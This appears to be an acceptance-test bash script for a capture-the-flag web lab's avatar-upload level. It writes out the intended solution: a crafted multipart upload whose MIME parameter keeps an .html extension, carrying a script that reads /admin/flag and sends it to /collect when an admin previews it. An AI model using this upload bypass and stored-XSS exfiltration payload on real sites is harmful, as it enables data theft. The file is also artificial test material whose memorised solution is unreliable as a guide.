#!/usr/bin/env bash
# 第 10 关验收：正常头像 / 预期链（MIME 参数导致扩展名回退 + 审核预览）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8110

echo "== 第 10 关 · Lantern Cloud 头像上传 =="
lab_down; lab_up; lab_wait /healthz

printf '\n[1] 正常业务\n'
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAusB9Y9Zl1sAAAAASUVORK5CYII=' | base64 -d > "$TMP/avatar.png"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "uid=u-1001" -F "avatar=@$TMP/avatar.png;type=image/png;filename=avatar.png" \
  "$BASE/api/avatar" || true)
assert_contains "$redir" "profile/u-1001?uploaded=1" "合法 PNG 头像上传成功"
page=$(curl -sS "$BASE/profile/u-1001")
assert_contains "$page" "u-u-1001-1.png" "资料页出现头像文件名"
assert_contains "$page" "待审核" "新头像显示待审核"
assert_contains "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/avatars/u-u-1001-1.png")" "200" "头像文件可访问"
code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$BASE/admin/review/u-1001")
assert_eq "$code" "302" "提交审核后返回资料页"
assert_contains "$(curl -sS "$BASE/profile/u-1001")" "已审核" "合法头像审核完成"

printf '\n[2] 反例\n'
printf '<?php echo 1; ?>\n' > "$TMP/avatar.php"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "uid=u-1001" -F "avatar=@$TMP/avatar.php;type=application/octet-stream;filename=avatar.php" \
  "$BASE/api/avatar" || true)
assert_contains "$redir" "error=type" "脚本扩展名被拒绝"
assert_not_contains "$(curl -sS "$BASE/profile/u-1001")" "avatar.php" "被拒绝的文件没有进入资料页"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/admin/flag")" "403" "无管理员凭据不能读取目标内容"

printf '\n[3] 无剧透（预期链之前）\n'
lab_spoiler / /profile/u-1001 /_lantern/assets/lantern.css

printf '\n[4] 预期链：MIME 参数 → 扩展名回退 → 审核预览执行\n'
python3 - "$TMP/avatar-req.bin" <<'PY'
import sys
b = '----lantern10'
html = '<html><body><script>fetch(\'/admin/flag\').then(function(r){return r.text()}).then(function(t){return fetch(\'/collect?uid=u-1001&data=\'+encodeURIComponent(t))})</script></body></html>'
body = (
    f'--{b}\r\nContent-Disposition: form-data; name="uid"\r\n\r\nu-1001\r\n'
    f'--{b}\r\nContent-Disposition: form-data; name="avatar"; filename="avatar.html"\r\n'
    f'Content-Type: image/jpeg;charset=utf-8\r\n\r\n{html}\r\n'
    f'--{b}--\r\n'
).encode()
open(sys.argv[1], 'wb').write(body)
PY
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -H 'Content-Type: multipart/form-data; boundary=----lantern10' \
  --data-binary "@$TMP/avatar-req.bin" "$BASE/api/avatar" || true)
assert_contains "$redir" "profile/u-1001?uploaded=1" "带 MIME 参数的头像被接受"
page=$(curl -sS "$BASE/profile/u-1001")
assert_contains "$page" "u-u-1001-2.html" "资料页保留 .html 扩展名"
assert_contains "$page" "image/jpeg;charset=utf-8" "资料页显示声明类型"
code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$BASE/admin/review/u-1001")
assert_eq "$code" "302" "恶意头像进入审核"
out=''
for _ in $(seq 1 30); do
  out=$(curl -sS "$BASE/profile/u-1001" || true)
  case "$out" in *"$FLAG"*) break ;; esac
  sleep 0.2
done
assert_contains "$out" "$FLAG" "审核预览执行头像脚本并回传目标内容"
assert_contains "$out" "已审核" "恶意头像同样走完审核"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/admin/flag")" "403" "玩家仍无法直接读取目标内容"

printf '\n[5] 重置\n'
lab_reset; lab_wait /healthz
assert_contains "$(curl -sS "$BASE/")" "未上传" "重置后头像状态归零"
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' \
  -F "uid=u-1001" -F "avatar=@$TMP/avatar.png;type=image/png;filename=again.png" \
  "$BASE/api/avatar" || true)
assert_contains "$redir" "profile/u-1001?uploaded=1" "重置后正常上传仍然成立"

lab_finish
